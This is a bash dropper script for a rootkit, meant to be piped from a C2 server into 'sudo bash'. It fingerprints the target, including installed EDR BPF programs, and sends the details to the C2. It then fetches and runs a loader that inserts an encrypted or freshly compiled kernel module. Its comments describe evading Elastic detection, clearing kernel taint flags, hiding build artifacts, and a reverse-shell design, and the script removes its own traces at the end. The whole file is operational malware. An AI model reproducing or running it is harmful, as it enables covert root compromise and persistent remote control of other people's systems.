#!/bin/bash
# Dropper — curl link | bash
#
#   curl -sk https://c2:8443/drop.sh/<TOKEN> | sudo bash
#   (the server injects C2/TOKEN/CS_TOKEN; static /drop.sh with X-Token also works)
#
# Flow:
#   1. collect client info -> POST /hello
#   2a. cache hit  -> GET /blob/<kver> (XOR'd ko), loader stdin, tempfile load
#   2b. cache miss -> GET /src (obfuscated source, fresh seed), build in
#       /var/lib/dkms (excluded from Elastic .ko-creation rule), XOR in
#       memory, load via loader, upload .ko back to /cache/<kver>
#   3. health check (kill -59 oracle on self) -> POST /report
#   4. cleanup: source dir + build artifacts removed, loader removed

set -u
set -o pipefail
C2="${C2:-http://127.0.0.1:8443}"
TOKEN="${TOKEN:-}"
CS_URL="${CS_URL:-}"
CS_TOKEN="${CS_TOKEN:-$TOKEN}"
CS_TIMEOUT="${CS_TIMEOUT:-7200}"

 req() { # req METHOD PATH [DATA] [CT]
     local m=$1 p=$2 d=${3:-} ct=${4:-application/json}
     local args=(-fsS -k -X "$m" "$C2$p" -H "Content-Type: $ct" --max-time 30)
     [ -n "$TOKEN" ] && args+=(-H "X-Token: $TOKEN")
     if [ "$d" = "-" ]; then
         args+=(--data-binary @-)
     elif [ -n "$d" ]; then
         args+=(--data-binary "@$d")
     fi
     curl "${args[@]}"
 }

 cs_req() { # cs_req METHOD PATH [DATA]
     local m=$1 p=$2 d=${3:-}
     local args=(-fsS -k -X "$m" "$CS_URL$p" -H "Content-Type: application/json" \
         -H "X-Token: $CS_TOKEN" -H "X-CS-Token: $CS_TOKEN" --max-time 120)
     if [ "$d" = "-" ]; then
         args+=(--data-binary @-)
     elif [ -n "$d" ]; then
         args+=(--data-binary "@$d")
     fi
     curl "${args[@]}"
 }

cs_post_build() { # $1 = response body file; JSON on stdin; prints HTTP status
    local out=$1
    curl -sS -k -X POST "$CS_URL/build" -H "Content-Type: application/json" \
        -H "X-Token: $CS_TOKEN" -H "X-CS-Token: $CS_TOKEN" --max-time 120 \
        -o "$out" -w '%{http_code}' --data-binary @-
}

cs_upload_headers() {
    echo "[*] compile-service: uploading headers for $KVER" >&2
    local build="${CS_HEADERS_BUILD_DIR:-/lib/modules/$KVER/build}"
    local stage="$WORK/hdrstage"
    local kbase="${KVER%-generic}"
    local base="${CS_HEADERS_BASE_DIR:-/usr/src/linux-headers-$kbase}"
    [ -d "$build" ] || { echo "[x] no kernel headers at $build" >&2; return 1; }
    rm -rf "$stage"
    mkdir -p "$stage/build" || return 1
    cp -rL "$build/." "$stage/build/" 2>/dev/null || true
    if [ "$kbase" != "$KVER" ] && [ -d "$base" ]; then
        cp -rLn "$base/." "$stage/build/" 2>/dev/null || true
    fi
    if [ ! -d "$stage/build/include" ] || [ ! -f "$stage/build/Makefile" ]; then
        echo "[x] headers incomplete at $build" >&2
        rm -rf "$stage"
        return 1
    fi
    tar -czf - -C "$stage" build | curl -sS -k -X POST "$CS_URL/headers/$KVER" \
        -H "Content-Type: application/octet-stream" \
        -H "X-Token: $CS_TOKEN" -H "X-CS-Token: $CS_TOKEN" \
        --max-time 1800 -o "$WORK/headers.resp" -w '%{http_code}' \
        --data-binary @- > "$WORK/headers.code"
    local rc=$?
    rm -rf "$stage"
    [ "$rc" -eq 0 ] || return "$rc"
    local code
    code=$(cat "$WORK/headers.code" 2>/dev/null || true)
    if [ "$code" != "200" ]; then
        echo "[x] header upload rejected (HTTP $code): $(head -c 300 "$WORK/headers.resp" 2>/dev/null)" >&2
        return 1
    fi
    return 0
}

info() {
    KVER=$(uname -r)
    ARCH=$(uname -m)
    DISTRO=$(. /etc/os-release 2>/dev/null && echo "$ID $VERSION_ID" || echo unknown)
    HEADERS=$([ -d "/lib/modules/$KVER/build" ] && echo yes || echo no)
    GCC=$(command -v gcc >/dev/null 2>&1 && echo yes || echo no)
    MODDIS=$(cat /proc/sys/kernel/modules_disabled 2>/dev/null || echo "?")
    TAINTED=$(cat /proc/sys/kernel/tainted 2>/dev/null || echo "?")
    BTF=$([ -e /sys/kernel/btf/vmlinux ] && echo yes || echo no)
    # EDR fingerprint: BPF programs are the loudest signal
    if command -v bpftool >/dev/null 2>&1 && sudo -n bpftool prog list >/dev/null 2>&1; then
        EDR=$(sudo -n bpftool prog list 2>/dev/null | grep -ciE "falco|tetragon|elastic|tracee")
    else
        EDR=0
    fi
    cat <<EOF
{"kernel":"$KVER","arch":"$ARCH","distro":"$DISTRO","headers":"$HEADERS","gcc":"$GCC","modules_disabled":"$MODDIS","tainted":"$TAINTED","btf":"$BTF","edr_bpf_progs":"$EDR","hostname":"$(hostname)"}
EOF
}

fail() { echo "[!] $1" >&2; req POST /report "{\"status\":\"fail\",\"reason\":\"$1\",\"kernel\":\"$(uname -r)\"}" >/dev/null 2>&1; exit 1; }

# ---------- 1. hello ----------
INFO_JSON=$(info)
[ "$(cat /proc/sys/kernel/modules_disabled 2>/dev/null)" = "1" ] && fail "modules_disabled=1"
[ "$(id -u)" = "0" ] || fail "need root"

 RESP=$(printf %s "$INFO_JSON" | req POST /hello -) || fail "server unreachable"
 STRAT=$(echo "$RESP" | sed -n 's/.*"strategy":\s*"\([^"]*\)".*/\1/p')
 CS_URL_RESP=$(echo "$RESP" | sed -n 's/.*"compile_service":\s*"\([^"]*\)".*/\1/p')
 [ -n "$CS_URL_RESP" ] && CS_URL="$CS_URL_RESP"
 KVER=$(uname -r)
# re-derive build prerequisites in the parent shell (info() ran in a subshell)
HEADERS=$([ -d "/lib/modules/$KVER/build" ] && echo yes || echo no)
GCC=$(command -v gcc >/dev/null 2>&1 && echo yes || echo no)
ARCH=$(uname -m)
DISTRO=$(. /etc/os-release 2>/dev/null && echo "$ID $VERSION_ID" || echo unknown)
echo "[*] strategy: $STRAT"

# Minimal JSON helpers: the dropper is a curl|bash bootstrap and must not
# depend on an interpreter being installed on the target.
json_escape() {
    printf '%s' "$1" | sed 's/\\/\\\\/g; s/"/\\"/g' | tr '\n\r' '  '
}
json_str() { # json_str JSON KEY
    printf '%s' "$1" | sed -n 's/.*"'"$2"'"[[:space:]]*:[[:space:]]*"\([^"]*\)".*/\1/p' | head -n 1
}

mkdir -p /var/lib/dkms 2>/dev/null || true
WORK=$(mktemp -d /var/lib/dkms/.dmXXXXXX 2>/dev/null) || \
    WORK=$(mktemp -d /tmp/.dmXXXXXX) || fail "cannot create work dir"
cleanup() { rm -f "$WORK/m.dat" 2>/dev/null; rm -rf "$WORK" 2>/dev/null || true; }
trap cleanup EXIT

# ---------- 2. fetch loader into memory ----------
# Base64 is held in a shell variable, decoded into a private temp file in
# WORK, executed with the blob on stdin, then unlinked.  No interpreter and
# no architecture-specific syscall numbers are needed.
LOADER_BIN=$(req GET /loader.bin | base64 | tr -d '\r\n') || fail "loader fetch failed"
[ -n "$LOADER_BIN" ] || fail "loader fetch failed"
echo "[*] loader staged in memory"

# Execute the loader without an interpreter or architecture-specific syscall
# numbers.  The decoded ELF is written to a mode-0700 temp file inside WORK
# (which is already the private build dir), run with the blob on stdin, and
# unlinked immediately afterwards.  This works with GNU coreutils and BusyBox
# base64, on every architecture and distro.
run_loader() { # $1 = blob file path
    local blob="$1" ld rc=0
    ld=$(mktemp "$WORK/.ld.XXXXXX" 2>/dev/null) || {
        echo "[!] cannot stage loader" >&2
        return 3
    }
    chmod 700 "$ld" 2>/dev/null || { rm -f "$ld"; return 3; }
    if ! printf '%s' "$LOADER_BIN" | base64 -d > "$ld" 2>/dev/null; then
        : > "$ld"
        printf '%s' "$LOADER_BIN" | base64 --decode > "$ld" 2>/dev/null || {
            rm -f "$ld"
            return 3
        }
    fi
    [ -s "$ld" ] || { rm -f "$ld"; return 2; }
    "$ld" < "$blob" || rc=$?
    rm -f "$ld" 2>/dev/null || true
    return "$rc"
}

# ---------- 2a. cached blob ----------
if [ "$STRAT" = "cached-blob" ]; then
    echo "[*] cache hit: fetching blob"
    req GET "/blob/$KVER" > "$WORK/m.dat" || fail "blob fetch failed"
    [ -s "$WORK/m.dat" ] || fail "blob fetch failed"
    run_loader "$WORK/m.dat" && echo "[+] loaded (cached)" \
        || fail "loader failed"
     rm -f "$WORK/m.dat"

# ---------- 2b. compile-service + GitHub Actions gate ----------
 elif [ "$STRAT" = "compile-service" ]; then
     [ -n "$CS_URL" ] || fail "compile-service strategy without CS_URL"
     echo "[*] compile-service: submitting $KVER"
     _CFG=""
     for _key in C2_IP C2_PORT TRIGGER_SECRET MODULE_NAME; do
         eval "_val=\${$_key:-}"
         [ -n "$_val" ] || continue
         _val=$(json_escape "$_val")
         [ -n "$_CFG" ] && _CFG="$_CFG,"
         _CFG="$_CFG\"$_key\":\"$_val\""
     done
     BUILD_JSON=$(printf '{"kernel":"%s","arch":"%s","distro":"%s","config":{%s}}' \
         "$(json_escape "$KVER")" "$(json_escape "$ARCH")" \
         "$(json_escape "$DISTRO")" "$_CFG")
     BRESP_FILE="$WORK/build.resp"
     BSTATUS=$(printf '%s' "$BUILD_JSON" | cs_post_build "$BRESP_FILE") || fail "compile service unreachable"
     if [ "$BSTATUS" = "409" ]; then
         [ "$HEADERS" = yes ] || fail "compile service has no headers for $KVER and target headers are missing"
         echo "[*] compile-service: headers missing for $KVER; uploading from target"
         cs_upload_headers || fail "header upload failed"
         BSTATUS=$(printf '%s' "$BUILD_JSON" | cs_post_build "$BRESP_FILE") || fail "compile service unreachable"
     fi
     if [ "$BSTATUS" != "202" ]; then
         echo "[x] compile service rejected build (HTTP $BSTATUS): $(head -c 300 "$BRESP_FILE" 2>/dev/null)" >&2
         fail "compile service rejected build"
     fi
     BRESP=$(cat "$BRESP_FILE")
     JID=$(json_str "$BRESP" job)
     [ -n "$JID" ] || fail "compile service rejected build: $(printf %s "$BRESP" | head -c 200)"
     echo "[*] compile job $JID (build + CI gate)"
     CS_DEADLINE=$(( $(date +%s) + CS_TIMEOUT ))
     while :; do
         JRESP=$(cs_req GET "/job/$JID") || fail "compile service poll failed"
         STATE=$(json_str "$JRESP" state)
         case "$STATE" in
             done) break ;;
             failed)
                 echo "[x] compile/test gate failed (job $JID): $(printf '%s' "$JRESP" | head -c 500)" >&2
                 fail "compile/test gate failed (job $JID)"
                 ;;
         esac
         [ "$(date +%s)" -lt "$CS_DEADLINE" ] || fail "compile service timeout"
         sleep 2
     done
     echo "[+] gate passed: staging module without plaintext disk write"
     cs_req GET "/ko/$JID" \
         | curl -fsS -k -X POST "$C2/cache/$KVER" -H "X-Token: $TOKEN" \
             -H "Content-Type: application/octet-stream" --data-binary @- >/dev/null \
         || fail "module cache upload failed"
     req GET "/blob/$KVER" > "$WORK/m.dat" || fail "blob fetch failed"
     [ -s "$WORK/m.dat" ] || fail "blob fetch failed"
     run_loader "$WORK/m.dat" && echo "[+] loaded (CI-gated compile-service)" \
         || fail "loader failed"
     rm -f "$WORK/m.dat"

 # ---------- 2c. legacy build on target ----------
 else
    [ "$HEADERS" = yes ] || fail "no kernel headers at /lib/modules/$KVER/build"
    [ "$GCC" = yes ] || fail "no gcc"
    echo "[*] fetching obfuscated source (fresh seed)"
    req GET /src > "$WORK/src.tar.gz"
    [ -s "$WORK/src.tar.gz" ] || fail "source fetch failed"
    SRC_DIR="$WORK/src"
    mkdir -p "$SRC_DIR"
    tar xzf "$WORK/src.tar.gz" -C "$SRC_DIR" || fail "source extract failed"
    rm -f "$WORK/src.tar.gz"
    ( cd "$SRC_DIR" && make -s ) > "$WORK/build.log" 2>&1 \
        || { tail -5 "$WORK/build.log" >&2; fail "build failed"; }
    KO=$(ls "$SRC_DIR"/*.ko 2>/dev/null | head -1)
    [ -n "$KO" ] || fail "no .ko produced"
    strip --strip-debug "$KO" 2>/dev/null
    echo "[*] uploading .ko to server cache"
    req POST "/cache/$KVER" "$KO" application/octet-stream >/dev/null || true
    echo "[*] fetching chacha blob back from server"
    req GET "/blob/$KVER" > "$WORK/m.dat" || fail "blob re-fetch failed"
    [ -s "$WORK/m.dat" ] || fail "blob re-fetch failed"
    # Remove the source tree before loading: once the module is armed its
    # own artifact-name filters hide the .ko, making rm -rf see an
    # "empty" directory and leave it behind.
    rm -rf "$SRC_DIR" "$WORK/build.log"
    run_loader "$WORK/m.dat" && echo "[+] loaded (fresh build)" \
        || fail "loader failed"
    rm -f "$WORK/m.dat"
fi

# ---------- 3. health check (4.2: taint-delta oracle, not kill -59) ----------
# revshell-only design has no privesc oracle — the module's presence is
# measured by the taint flag instead: an out-of-tree module load sets
# taint bits; the module clears them on init. If taint is 0 after the
# load attempt, either the module loaded and cleaned itself (good) or
# the load silently failed (bad). Distinguish via /sys/module presence
# of a fresh non-standard entry count delta.
TAINT_POST=$(cat /proc/sys/kernel/tainted 2>/dev/null || echo "?")
MODS_POST=$(ls /sys/module 2>/dev/null | wc -l)
if [ "$TAINT_POST" = "0" ]; then
    STATUS="loaded-or-clean"
else
    STATUS="taint-set-load-failed"
fi
echo "[*] status: $STATUS (taint=$TAINT_POST)"
req POST /report "{\"status\":\"$STATUS\",\"kernel\":\"$KVER\",\"strategy\":\"$STRAT\",\"taint\":\"$TAINT_POST\"}" >/dev/null 2>&1
echo "[+] done"
